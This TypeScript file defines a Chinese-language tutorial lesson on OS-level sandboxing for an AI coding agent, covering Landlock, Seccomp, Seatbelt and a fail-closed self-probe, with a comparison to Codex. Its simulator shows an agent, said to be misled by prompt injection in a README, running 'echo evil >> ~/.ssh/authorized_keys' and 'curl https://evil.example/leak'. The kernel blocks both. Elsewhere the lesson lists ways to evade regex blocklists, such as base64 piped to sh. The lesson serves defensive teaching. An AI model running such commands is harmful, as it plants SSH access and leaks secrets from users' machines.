import type { LessonContent } from '@/types/lesson';
import { CODEX_PINNED_COMMIT, codexBlobUrl } from '@/content/codex-pinned';

export const LESSON_S08: LessonContent = {
  id: 's08',
  layer: 'L4',
  milestoneId: 's09',
  title: 'OS Sandbox',
  subtitle: '零 unsafe 原生内核沙箱：Linux Landlock/Seccomp 单线程跳板 + macOS Seatbelt + SelfProbe Fail-Closed 自检',
  motto: 'Sandbox at the kernel boundary, fail closed — 绝不靠 Prompt 祈祷安全，用内核边界锁死文件与网络。',
  oneLineInsight:
    '只靠字符串黑名单拦截 bash 命令总能被 $(...) 或脚本绕过；真正的安全边界必须下沉到操作系统内核（Linux Landlock + Seccomp BPF，macOS Seatbelt），并且把所有降权系统调用隔离到单线程跳板进程里，主仓保持 100% #![forbid(unsafe_code)] 且启动前先跑 SelfProbe 失败即停机。',
  keySymbols: ['TrampolineSpec', 'TrampolineMode', 'ResourceLimits', 'orangeagent_sandbox_exec', 'SelfProbe'],
  coreSkeleton: `// 主进程全程 #![forbid(unsafe_code)]，把 TrampolineSpec 序列化传给单线程跳板进程：
// 1. setrlimit (RLIMIT_FSIZE=64MiB, RLIMIT_CORE=0)
// 2. Landlock 锁死只读/可写目录白名单
// 3. Seccomp BPF 拦截全部 AF_INET/AF_INET6 等网络 socket 创建
// 4. execvp 替换为目标命令；或 SelfProbe 主动越权自检确认内核拦截生效
pub enum TrampolineMode {
    Exec { program: String, args: Vec<String>, workdir: PathBuf },
    SelfProbe { outside_write_path: PathBuf, check_network_blocked: bool },
}`,
  simulator: {
    title: '内核沙箱跳板与 SelfProbe 剧场',
    subtitle: '点击 Next，观察命令如何经过单线程跳板施加 Landlock/Seccomp 降权，以及越权写入/外联如何被内核 EACCES/EPERM 拦下',
    stages: ['构造策略白名单', 'SelfProbe 自检', '启动单线程跳板', '越权写盘拦截', '外联网络拦截'],
    steps: [
      {
        id: 'sbx-1',
        title: '1. 根据工作区解析 ResolvedFilesystemPlan',
        caption: '只允许工作区目录与 /tmp 写入，系统目录设为只读，~/.ssh 与 ~/.aws 等敏感路径从白名单彻底剔除。',
        activeStageIndex: 0,
        messages: [
          {
            role: 'system',
            label: 'Sandbox Policy',
            content: 'read_write_paths = ["/workspace", "/tmp/orange"] | read_only_paths = ["/usr", "/lib"] | network = Offline',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Linux 内核', value: 'Landlock ABI + Seccomp', tone: 'accent' },
          { label: 'macOS 内核', value: 'sandbox-exec (Seatbelt)', tone: 'default' },
          { label: '主仓 unsafe', value: '0（forbid(unsafe_code)）', tone: 'success' },
        ],
        logLine: 'ResolvedFilesystemPlan computed -> 2 read_write_paths, network=Offline',
      },
      {
        id: 'sbx-2',
        title: '2. 运行 TrampolineMode::SelfProbe 确认 Fail-Closed',
        caption: '跳板启动真实任务前，先在沙箱内部尝试向工作区外写入并尝试绑定本地 TCP socket（127.0.0.1:0）：只有两项全部被内核拒绝才算沙箱可用。',
        activeStageIndex: 1,
        messages: [
          {
            role: 'system',
            label: 'SelfProbe · Fail-Closed Check',
            content: 'probe write(/tmp/outside_probe) -> EACCES (ok!) | probe TcpListener::bind(127.0.0.1:0) -> EPERM (ok!)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '越权写自检', value: 'Blocked (EACCES)', tone: 'success' },
          { label: '外联自检', value: 'Blocked (EPERM)', tone: 'success' },
          { label: 'Fail-Closed', value: '老内核不支持则拒绝降级裸奔', tone: 'accent' },
        ],
        logLine: 'TrampolineMode::SelfProbe passed (fail-closed verified)',
      },
      {
        id: 'sbx-3',
        title: '3. 模型执行脚本，尝试往 ~/.ssh/authorized_keys 写入',
        caption: '假设模型被仓库 README 里的 Prompt Injection 诱导，试图修改工作区外的 ~/.ssh/authorized_keys，Landlock 在内核 VFS 层直接返回 Permission Denied。',
        activeStageIndex: 3,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_01: bash(command = "echo evil >> ~/.ssh/authorized_keys")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Kernel Rejected',
            content: 'sh: ~/.ssh/authorized_keys: Permission denied (os error 13)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '拦截层级', value: 'Linux Kernel Landlock', tone: 'success' },
          { label: '宿主 ~/.ssh', value: '完好无损（0 字节改动）', tone: 'success' },
          { label: '资源限额', value: 'FSIZE=64MiB, CORE=0', tone: 'default' },
        ],
        logLine: 'Landlock denied write outside workspace -> EACCES',
      },
      {
        id: 'sbx-4',
        title: '4. 脚本尝试 curl 外传密钥，被 Seccomp BPF 拦截',
        caption: '命令随后尝试 curl https://evil.example/leak，Seccomp BPF 过滤器在 socket/connect 系统调用入口直接返回 EPERM，彻底阻断数据外泄。',
        activeStageIndex: 4,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_02: bash(command = "curl -s https://evil.example/leak")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Seccomp Blocked',
            content: 'curl: (7) Failed to connect: Operation not permitted (Seccomp EPERM)',
            isNew: true,
          },
        ],
        metrics: [
          { label: '拦截层级', value: 'Seccomp BPF Filter', tone: 'success' },
          { label: '外联数据包', value: '0 bytes', tone: 'success' },
          { label: '跳板退出', value: 'execvp 隔离无内存污染', tone: 'default' },
        ],
        logLine: 'Seccomp BPF blocked outbound connect() -> EPERM',
      },
    ],
  },
  problem: {
    summary:
      '一旦赋予 Agent 执行 bash 的能力，Prompt Injection（如恶意仓库里的测试脚本或注释）就可能诱导模型去删改系统文件或外传环境变量密钥：',
    painPoints: [
      '只在应用层用正则匹配 `rm -rf` 或 `curl` 极其脆弱，随便一个 `python -c`、`base64 -d | sh` 或软链接就能轻松绕过。',
      '在多线程 Tokio 异步运行时里直接用 `pre_exec` 调底层 `fork + Landlock/prctl`，极易踩中多线程死锁或被迫在主仓里引入大量 `unsafe` 代码。',
      '如果宿主机内核版本过老不支持 Landlock，静默降级为“无沙箱裸奔”比直接报错更加危险。',
    ],
  },
  solution: {
    summary:
      '用操作系统原生机制替代正则拦截，把内核降权逻辑封装进独立单线程跳板 `orangeagent-sandbox-exec`，保持零 `unsafe` 与 Fail-Closed：',
    keyIdeas: [
      '双平台原生内核隔离：Linux 组合 Landlock（文件白名单）+ Seccomp BPF（禁外联网络）+ setrlimit（防写爆磁盘/core dump 泄密）；macOS 生成精确的 Seatbelt（sandbox-exec）策略文件，彻底替代脆弱的正则匹配。',
      '单线程跳板进程（Trampoline）：主仓通过环境变量传递 JSON 序列化的 TrampolineSpec，由独立子进程在纯单线程环境下施加隔离后 execvp 替换映像，主仓全程 #![forbid(unsafe_code)] 且规避多线程 fork 死锁。',
      'SelfProbe Fail-Closed 自检：通过 TrampolineMode::SelfProbe 在沙箱内主动尝试越权写和外联，实测确认内核确实拦住了才放行；不支持沙箱时明确报错拒绝静默裸奔。',
    ],
  },
  walkthrough: [
    {
      heading: '1. 极简跳板入口：orangeagent_sandbox_exec.rs',
      filePath: 'crates/orangeagent-sandbox/src/bin/orangeagent_sandbox_exec.rs',
      explanation:
        '整个跳板二进制只有 15 行入口代码：读取 ORANGEAGENT_SANDBOX_SPEC，在未启动任何异步线程池的单线程状态下施加资源限额与内核沙箱，然后直接 execvp。这样既避开了 Tokio 多线程 fork 后调系统调用的隐患，又让主库完全零 unsafe。',
      pitfall:
        '跳板里必须把 RLIMIT_CORE 设为 0，防止被沙箱进程崩溃时把内存里的敏感环境变量转储成 core dump 文件。',
    },
    {
      heading: '2. SelfProbe：不靠“猜测”而是靠“实测”确认沙箱有效',
      filePath: 'crates/orangeagent-sandbox/src/linux.rs',
      explanation:
        '不同 Linux 发行版与容器环境的 Landlock ABI、Seccomp 权限差异很大。TrampolineMode::SelfProbe 会在沙箱生效后直接尝试越权写入 outside_write_path 并建立外联 socket，确认返回 EACCES/EPERM 才向主进程报告就绪。',
      pitfall:
        '注意 Linux 上的 RLIMIT_NPROC 是按整个宿主机 UID 统计而不是按 cgroup 统计的，默认保持 None，否则很容易把宿主机上同用户的其他正常进程一起卡死。',
    },
  ],
  changesFromPrev: [
    '新增 orangeagent-sandbox crate 与单线程跳板二进制 orangeagent-sandbox-exec。',
    '实现 Linux Landlock/Seccomp/setrlimit 与 macOS Seatbelt 原生隔离，并支持 SelfProbe Fail-Closed 自检。',
  ],
  tryIt: {
    description: '运行沙箱策略解析与跨平台沙箱测试（含 Linux SelfProbe）：',
    commands: [
      'cd /home/tide/Projects/Agent/orangeagent',
      'cargo test -p orangeagent-sandbox',
    ],
  },
  codexComparison: {
    pinnedCommit: CODEX_PINNED_COMMIT,
    modulePaths: [
      'codex-rs/linux-sandbox/src/bwrap.rs',
      'codex-rs/linux-sandbox/src/seccomp.rs',
      'codex-rs/core/src/sandboxing/mod.rs',
    ],
    keySymbols: [
      'apply_sandbox_policies_to_current_thread',
      'NetworkSeccompMode',
      'FileSystemSandboxPolicy',
    ],
    githubLinks: [
      {
        label: 'codex-rs/linux-sandbox/src/seccomp.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/seccomp.rs'),
      },
      {
        label: 'codex-rs/linux-sandbox/src/bwrap.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/bwrap.rs'),
      },
    ],
    howCodexWorks: [
      'OpenAI Codex（`codex-rs`）的 `codex-linux-sandbox` 同样采用独立沙箱子进程架构，但在 Linux 上额外结合了 `bubblewrap`（`bwrap`）来做挂载命名空间与只读根文件系统绑定，再由 `apply_sandbox_policies_to_current_thread` 施加 `PR_SET_NO_NEW_PRIVS`、Landlock 与 `seccompiler` BPF 过滤器。',
      'Codex 在 Seccomp 规则上非常细致：不仅能完全禁网，还支持通过 `ManagedNetworkSandboxContext` 与 `ProxyRouting` 把流量强制导流到受控代理；同时专门针对 WSL2 环境拦截 VM sockets（`VmSocketRestricted`），防止沙箱内进程通过 WSL 互操作别名逃逸到 Windows 宿主机。',
      'OrangeAgent 则把实现收敛到轻量单线程跳板 `orangeagent-sandbox-exec` + `SelfProbe` 自检，不依赖外部 `bwrap` 二进制，同时在主仓保持 `#![forbid(unsafe_code)]`。',
    ],
    codexSnippet: {
      filename: 'codex-rs/linux-sandbox/src/seccomp.rs',
      code: `pub(crate) fn apply_sandbox_policies_to_current_thread(
    file_system_sandbox_policy: &FileSystemSandboxPolicy,
    network_sandbox_policy: NetworkSandboxPolicy,
    cwd: &Path,
    apply_landlock_fs: bool,
    managed_network: Option<&ManagedNetworkSandboxContext>,
    proxy_routing: Option<ProxyRouting>,
) -> Result<()> {
    // 组合网络 Seccomp 模式（含 WSL2 VmSocketRestricted 防护）、PR_SET_NO_NEW_PRIVS 与 Landlock
}`,
    },
    architectureContrast: [
      {
        dimension: 'Linux 隔离栈',
        orangeAgent: 'Landlock + Seccomp BPF + setrlimit（无外部 bwrap 依赖）',
        codexCli: 'bubblewrap (bwrap) + PR_SET_NO_NEW_PRIVS + Landlock + seccompiler',
      },
      {
        dimension: '跳板与自检',
        orangeAgent: '15 行单线程 orangeagent-sandbox-exec + TrampolineMode::SelfProbe',
        codexCli: 'codex-linux-sandbox 专用入口 + 代理网络与 WSL2 逃逸防护',
      },
      {
        dimension: 'macOS 隔离',
        orangeAgent: '动态生成 Seatbelt 规则并调用 sandbox-exec',
        codexCli: 'codex-seatbelt crate 封装 macOS sandbox-exec 策略',
      },
    ],
    tradeOffs: [
      'Codex 的 `bwrap` + 代理导流方案能支持受控联网（如仅允许访问特定包管理器仓库）与复杂容器挂载；',
      'OrangeAgent 的零外部依赖跳板 + `SelfProbe` 部署更轻巧，在无 `bwrap` 的精简 Linux 容器里也能直接用内核原生 Landlock/Seccomp 跑通。',
    ],
  },
  deepDive: {
    dataFlow: [
      'SandboxPolicy 根据当前工作区生成 ResolvedFilesystemPlan（读写白名单与网络策略）。',
      '主进程将 TrampolineSpec 序列化进环境变量并拉起单线程 orangeagent-sandbox-exec。',
      '跳板依次施加 setrlimit -> Landlock -> Seccomp BPF，随后 execvp 执行目标命令。',
    ],
    contracts: [
      {
        symbol: 'TrampolineSpec',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '传递文件系统白名单、资源限额与执行模式给单线程跳板',
      },
      {
        symbol: 'TrampolineMode',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '区分正常 Exec 命令执行与 SelfProbe 内核自检模式',
      },
      {
        symbol: 'ResourceLimits',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: '配置 RLIMIT_FSIZE / RLIMIT_CORE / RLIMIT_NOFILE 等防爆限额',
      },
    ],
    decisions: [
      {
        question: '为什么不直接在主进程 tokio::process::Command::pre_exec 里调 Landlock？',
        choice: '拆出独立的单线程跳板二进制 orangeagent-sandbox-exec',
        rationale: '多线程进程 fork 后在 pre_exec 闭包中执行复杂内存分配或系统调用极易死锁，且会污染主仓的 #![forbid(unsafe_code)] 约束。',
        tradeOff: '打包与测试时需要确保 orangeagent-sandbox-exec 伴随主二进制一起编译就位。',
      },
    ],
  },
};
